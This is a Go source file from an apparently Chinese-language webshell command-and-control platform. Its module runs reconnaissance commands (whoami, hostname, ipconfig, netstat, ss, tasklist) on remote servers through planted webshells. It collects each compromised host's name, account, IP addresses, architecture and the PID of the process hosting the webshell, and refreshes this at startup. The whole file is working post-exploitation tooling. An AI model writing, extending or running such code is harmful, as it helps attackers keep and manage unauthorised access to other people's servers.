package bridge

import (
	"context"
	"fmt"
	"net"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"xuantong/webshelllistener/engines"
)

// 主机信息回传（HostInfoMsg 的填充逻辑）。
//
// master 的主机详情页要这几项（web-client `hostView`）：
//
//	hostname ← hostname          主机名
//	username ← username          运行账户
//	local_ip ← local_ip          主机本地 IP
//	remote_ip ← remote_ip        出口 IP（webshell 没有「回连」，这里填我们实际拨的地址）
//	os_version / cpu             OsInfo / ProcessArch
//	current_process              PID（跑着这段马的那个进程）
//
// basics 各语言给的不一样：PHP 有 SERVER_ADDR/PHP_OS，ASP 会把整份 ServerVariables
// 和系统环境变量都吐出来（含 COMPUTERNAME / LOCAL_ADDR），Java/C# 只有 OsInfo、
// CurrentUser、ProcessArch 这几个。所以策略是「basics 优先，缺的用一条命令补」：
// 主机名靠 `hostname`，本地 IP 靠 `hostname -I` / `ipconfig`，PID 靠「谁在监听这个端口」
// （`ss -ltnp` / `netstat -ano`）——这样不依赖具体语言，也不用改官方 payload。

// infoTTL 是探测缓存的保鲜期：超过就重新探一次（主机改名 / IP 变化都能跟上）。
const infoTTL = 10 * time.Minute

// probeKey 记录探测时间（Unix 秒），存在 Host.Info 里随台账一起持久化。
const probeKey = "_probed"

// ensureInfo 在信息缺失或过期时探测一次并写回台账。
//
// 调用点都在「已经拿到会话」的地方（任务执行 / 主机详情），并且持该主机的串行锁，
// 避免两个请求同时探测把会话打乱。
func (n *Node) ensureInfo(ctx context.Context, hostID string, ses engines.Session, h *engines.Host) map[string]string {
	info := map[string]string{}
	for k, v := range h.Info {
		info[k] = v
	}
	if !infoStale(info) {
		// 能走到这里说明会话已经建立成功——顺手把在线状态刷一下（重启后第一次
		// 打开列表/详情就靠这一句把「离线」改成「在线」）。
		n.store.Touch(hostID, true, nil)
		return info
	}
	probed := n.probeInfo(ctx, ses, h)
	for k, v := range probed {
		if v != "" {
			info[k] = v
		}
	}
	info[probeKey] = strconv.FormatInt(time.Now().Unix(), 10)
	n.store.Touch(hostID, true, info)
	return info
}

// ProbeInfo 强制探测一次主机信息并写回台账（控制台与联调工具共用）。
func (n *Node) ProbeInfo(ctx context.Context, hostID string) (map[string]string, error) {
	lock := n.store.HostLock(hostID)
	lock.Lock()
	defer lock.Unlock()

	ses, hh, err := n.store.Session(ctx, hostID)
	if err != nil {
		return nil, err
	}
	if hh.Info != nil {
		delete(hh.Info, probeKey) // 忽略保鲜期，强制重探
	}
	return n.ensureInfo(ctx, hostID, ses, hh), nil
}

// infoStale 判断是否需要重新探测。
func infoStale(info map[string]string) bool {
	if info == nil {
		return true
	}
	v := strings.TrimSpace(info[probeKey])
	if v == "" {
		return true
	}
	ts, err := strconv.ParseInt(v, 10, 64)
	if err != nil {
		return true
	}
	return time.Since(time.Unix(ts, 0)) > infoTTL
}

// probeInfo 采集主机信息：basics + 少量命令补全，返回要合并进台账的键值。
func (n *Node) probeInfo(ctx context.Context, ses engines.Session, h *engines.Host) map[string]string {
	out := map[string]string{}

	// ① basics（拿 OsInfo / CurrentUser / ProcessArch / 各语言自带字段）
	if basic, err := ses.Info(ctx); err == nil {
		for k, v := range basic {
			out[k] = strings.TrimSpace(v)
		}
	}

	osType := osTypeOf(out, h)
	out["OsType"] = osType

	// ② 主机名：basics 里可能已有（ASP 的 COMPUTERNAME / SERVER_NAME）
	hostname := firstNonEmpty(out["COMPUTERNAME"], out["ComputerName"], out["hostname"], out["HOSTNAME"])
	if hostname == "" {
		if v, err := execTrim(ctx, ses, "hostname"); err == nil && v != "" {
			hostname = firstLine(v)
		}
	}
	if hostname == "" {
		hostname = firstNonEmpty(out["SERVER_NAME"], out["CurrentUser"])
	}
	out["hostname"] = hostname

	// 架构归一：Java 给 "64"，ASP 的 PROCESSOR_ARCHITECTURE 给 "AMD64"
	out["ProcessArch"] = archName(firstNonEmpty(out["ProcessArch"], out["PROCESSOR_ARCHITECTURE"], out["PROCESSOR_ARCHITEW6432"]))

	// ③ 本地 IP：basics 优先（PHP SERVER_ADDR / ASP LOCAL_ADDR），否则问系统
	localIP := firstNonEmpty(out["LOCAL_ADDR"], out["SERVER_ADDR"], out["LocalIp"], out["IPAddress"])
	if !validIP(localIP) {
		localIP = n.probeLocalIP(ctx, ses, osType)
	}
	if localIP != "" {
		out["LocalIp"] = localIP
	}

	// ②b 运行账户：basics 里没有（ASP 的 LOGON_USER 在匿名认证下是空的）就问系统
	if out["CurrentUser"] == "" {
		if v, err := execTrim(ctx, ses, "whoami"); err == nil {
			// ASP 以 IUSR 跑，whoami 会直接回「错误: 拒绝访问。」——这种不是账户名
			if user := cleanUser(firstLine(v)); user != "" {
				out["CurrentUser"] = user
			}
		}
	}

	// ④ PID：谁在监听这个马的端口，谁就是「跑着这段马的进程」
	if pid := n.probePID(ctx, ses, osType, h.Addr); pid != "" {
		out["CurrentProcess"] = pid
	}

	return out
}

// probeLocalIP 用系统命令取本机地址。
func (n *Node) probeLocalIP(ctx context.Context, ses engines.Session, osType string) string {
	if osType == "windows" {
		if v, err := execTrim(ctx, ses, "ipconfig"); err == nil {
			for _, ln := range splitLines(v) {
				if !strings.Contains(strings.ToLower(ln), "ipv4") {
					continue
				}
				if i := strings.LastIndex(ln, ":"); i >= 0 {
					ip := strings.TrimSpace(ln[i+1:])
					if validIP(ip) {
						return ip
					}
				}
			}
		}
		return ""
	}
	// Linux / Unix：hostname -I 最省事；不支持的发行版再解析 ip -4 addr
	if v, err := execTrim(ctx, ses, "hostname -I"); err == nil {
		for _, f := range strings.Fields(v) {
			if validIP(f) {
				return f
			}
		}
	}
	if v, err := execTrim(ctx, ses, "ip -4 addr"); err == nil {
		for _, ln := range splitLines(v) {
			ln = strings.TrimSpace(ln)
			if !strings.HasPrefix(ln, "inet ") {
				continue
			}
			f := strings.Fields(ln)
			if len(f) >= 2 {
				ip := strings.SplitN(f[1], "/", 2)[0]
				if validIP(ip) {
					return ip
				}
			}
		}
	}
	return ""
}

// probePID 取「监听该端口」的进程号：webshell 的代码就跑在这个进程里。
//
// 比 `getmypid()` 通用：不依赖语言、不需要投放额外代码，四个引擎都能用。
func (n *Node) probePID(ctx context.Context, ses engines.Session, osType, addr string) string {
	_, port := urlHostPort(addr)
	if port == "" {
		return ""
	}
	if osType == "windows" {
		if v, err := execTrim(ctx, ses, "netstat -ano"); err == nil {
			for _, ln := range splitLines(v) {
				if !strings.Contains(ln, "LISTENING") || !localAddrHasPort(ln, port) {
					continue
				}
				f := strings.Fields(ln)
				// pid=4 是 HTTP.SYS（System）：IIS 站点端口都记在它名下，
				// 真正跑 ASP.NET / ASP 的是 w3wp.exe，交给下面的兜底。
				if pid := f[len(f)-1]; isPID(pid) && pid != "4" {
					return pid
				}
			}
		}
		// IIS / Apache：列出全部进程按映像名挑（不能用 /FI "IMAGENAME eq ..."：
		// Java/C# 的 exec 不保留引号，过滤器会拆成两个参数直接报「无效选项 eq」）
		if v, err := execTrim(ctx, ses, "tasklist /FO CSV /NH"); err == nil {
			if pid := csvPickImage(v, "w3wp.exe", "httpd.exe", "php-cgi.exe", "php.exe"); pid != "" {
				return pid
			}
		}
		return ""
	}
	// Linux：ss 优先（netstat 在新发行版里常常没装）。
	// 只认 LISTEN 行：`ss` 默认会把 ESTABLISHED 也列出来，那些行属于「连到 8888
	// 的客户端」（比如我们自己），拿它们的 pid 会得到完全无关的进程。
	for _, cmd := range []string{"ss -ltnp", "netstat -ltnp"} {
		v, err := execTrim(ctx, ses, cmd)
		if err != nil {
			continue
		}
		for _, ln := range splitLines(v) {
			if !strings.Contains(strings.ToUpper(ln), "LISTEN") || !localAddrHasPort(ln, port) {
				continue
			}
			if pid := parseSSPid(ln); pid != "" {
				return pid
			}
		}
	}
	return ""
}

// localAddrHasPort 判断这一行的「本地地址」列是不是这个端口（前 5 列里找，
// 避免把对端地址里的同号端口当成命中）。
func localAddrHasPort(line, port string) bool {
	f := strings.Fields(line)
	if len(f) < 2 {
		return false
	}
	// Windows netstat 的本地地址是第 2 列（TCP/0.0.0.0:80/…），
	// ss 与 netstat -ltnp 是第 4 列。
	idx := 3
	switch strings.ToUpper(f[0]) {
	case "TCP", "UDP", "TCP6", "UDP6", "TCPV6", "UDPV6":
		idx = 1
	}
	return len(f) > idx && strings.HasSuffix(f[idx], ":"+port)
}

// csvPickImage 在 tasklist CSV 输出里找指定映像名的 PID：
//
//	"w3wp.exe","1234","Console","1","120,000 K"
//
// 按传入顺序优先（IIS 的 w3wp 排在 Apache / PHP 前面）。
func csvPickImage(out string, images ...string) string {
	type row struct{ img, pid string }
	var rows []row
	for _, ln := range splitLines(out) {
		parts := strings.Split(ln, `","`)
		if len(parts) < 2 {
			continue
		}
		img := strings.Trim(strings.ToLower(parts[0]), `" `)
		pid := strings.Trim(parts[1], `" `)
		if img != "" && isPID(pid) {
			rows = append(rows, row{img, pid})
		}
	}
	for _, want := range images {
		for _, r := range rows {
			if r.img == strings.ToLower(want) {
				return r.pid
			}
		}
	}
	return ""
}

// ssPairRe 匹配 ss 输出里的 `("php",pid=89327,fd=4)` 三元组。
var ssPairRe = regexp.MustCompile(`\("([^"]{1,64})",pid=(\d+)`)

// ephemeralComm 是「只是继承了监听 socket 的临时子进程」。
//
// php -S、Tomcat 这类服务会把监听 fd 交给 fork 出来的 sh / ss，于是 `ss -ltnp`
// 里同一个端口会挂上 ss、sh 的 pid——取第一个就会拿到秒生秒灭的进程号。
var ephemeralComm = map[string]bool{
	"ss": true, "netstat": true, "ps": true, "grep": true, "awk": true,
	"sh": true, "bash": true, "dash": true, "ash": true,
	"cmd": true, "cmd.exe": true,
}

func parseSSPid(line string) string {
	for _, m := range ssPairRe.FindAllStringSubmatch(line, -1) {
		if ephemeralComm[strings.ToLower(m[1])] {
			continue
		}
		return m[2]
	}
	// netstat -ltnp：最后一列形如 1234/php（没有 comm 引号形式）
	f := strings.Fields(line)
	if len(f) == 0 {
		return ""
	}
	last := f[len(f)-1]
	if i := strings.IndexByte(last, '/'); i > 0 && isPID(last[:i]) &&
		!ephemeralComm[strings.ToLower(last[i+1:])] {
		return last[:i]
	}
	return ""
}

// execTrim 执行一条命令并去掉首尾空白（失败返回 error，由调用方决定忽略）。
func execTrim(ctx context.Context, ses engines.Session, cmd string) (string, error) {
	out, err := ses.Exec(ctx, cmd)
	if err != nil {
		return "", err
	}
	out = strings.TrimSpace(out)
	if out == "" {
		return "", fmt.Errorf("空输出")
	}
	return out, nil
}

// osTypeOf 判定目标系统：basics 的 OsInfo/PHP_OS 里带 windows 即 Windows。
func osTypeOf(info map[string]string, h *engines.Host) string {
	probe := strings.ToLower(strings.Join([]string{
		info["OsInfo"], info["PHP_OS"], info["OS"], info["os"],
	}, " "))
	if strings.Contains(probe, "windows") || strings.Contains(probe, "win32") ||
		strings.Contains(probe, "winnt") {
		return "windows"
	}
	if strings.Contains(strings.ToLower(h.Addr), "\\") {
		return "windows"
	}
	return "linux"
}

// urlHostPort 从马的地址里取 host 与 port（无端口时按 scheme 推 80/443）。
func urlHostPort(addr string) (host, port string) {
	a := strings.TrimSpace(addr)
	if !strings.Contains(a, "://") {
		a = "http://" + a
	}
	u, err := url.Parse(a)
	if err != nil {
		return "", ""
	}
	host = u.Hostname()
	port = u.Port()
	if port == "" {
		if u.Scheme == "https" {
			port = "443"
		} else {
			port = "80"
		}
	}
	return host, port
}

// remoteIPOf 取「出口 IP」：正常情况下就是我们拨的马地址；但地址是 127.0.0.1 /
// localhost 时（监听器与 webshell 同机）那个值没有意义，回落成主机自己的 IP。
func remoteIPOf(addr string, info map[string]string) string {
	h := hostOf(addr)
	if h == "" || h == "localhost" || strings.HasPrefix(h, "127.") {
		return firstNonEmpty(info["LocalIp"], info["LOCAL_ADDR"], info["SERVER_ADDR"])
	}
	return h
}

// hostOf 取地址里的主机部分（用于填「出口 IP」——我们实际拨的地址）。
func hostOf(addr string) string {
	host, _ := urlHostPort(addr)
	return host
}

// cleanUser 过滤掉命令报错文本，只保留看起来像账户名的输出。
func cleanUser(s string) string {
	s = strings.TrimSpace(s)
	if s == "" || len(s) > 128 {
		return ""
	}
	for _, r := range s { // 账户名只允许这些字符（含 "NT AUTHORITY\SYSTEM" 这种带空格的）
		if !strings.ContainsRune(`abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_.\@/- `, r) {
			return ""
		}
	}
	lower := strings.ToLower(s)
	for _, bad := range []string{"错误", "拒绝", "无法", "不足", "error", "denied", "denied", "not", "usage", "invalid", "失败"} {
		if strings.Contains(lower, bad) {
			return ""
		}
	}
	return s
}

// archName 把各语言给的架构串归一到 master 前端习惯的写法（x64 / x86 / arm64）。
func archName(s string) string {
	switch strings.ToLower(strings.TrimSpace(s)) {
	case "64", "x64", "amd64", "x86_64", "em64t":
		return "x64"
	case "32", "x86", "i386", "i686":
		return "x86"
	case "arm64", "aarch64":
		return "arm64"
	}
	return strings.TrimSpace(s)
}

func validIP(s string) bool {
	s = strings.TrimSpace(s)
	if s == "" || strings.HasPrefix(s, "127.") || s == "::1" {
		return false
	}
	return net.ParseIP(s) != nil
}

func isPID(s string) bool {
	n, err := strconv.Atoi(s)
	return err == nil && n > 0
}

func splitLines(s string) []string {
	s = strings.ReplaceAll(s, "\r\n", "\n")
	return strings.Split(s, "\n")
}

func firstLine(s string) string {
	if i := strings.IndexAny(s, "\r\n"); i >= 0 {
		return strings.TrimSpace(s[:i])
	}
	return strings.TrimSpace(s)
}

// probeOnce 进程内只触发一次「启动补探」：把重启后标成离线的主机挨个探一遍。
//
// 主机的「在线」对 webshell 来说就是「刚才那条命令通了没有」，没有心跳可等；
// 不补这一轮，重启后的第一屏主机列表会全是离线 + 空字段。
func (n *Node) probeOnce() {
	if !n.bootProbed.CompareAndSwap(false, true) {
		return
	}
	go n.probeAll(context.Background())
}

// BootProbe 在 gRPC 服务起来之前同步补探一轮：这样 master 的第一次列表请求
// 就是完整信息 + 正确在线状态，不用等下一轮轮询。
func (n *Node) BootProbe(ctx context.Context) {
	if !n.bootProbed.CompareAndSwap(false, true) {
		return
	}
	n.probeAll(ctx)
}

// probeAll 挨个探测（跳过已在线的），单台超时 8 秒。
func (n *Node) probeAll(ctx context.Context) {
	for _, h := range n.store.List() {
		if h.Online {
			continue
		}
		if ctx.Err() != nil {
			return
		}
		lock := n.store.HostLock(h.ID)
		if !lock.TryLock() {
			continue
		}
		pctx, cancel := context.WithTimeout(ctx, 8*time.Second)
		if ses, hh, err := n.store.Session(pctx, h.ID); err == nil {
			n.ensureInfo(pctx, h.ID, ses, hh)
		}
		cancel()
		lock.Unlock()
	}
}
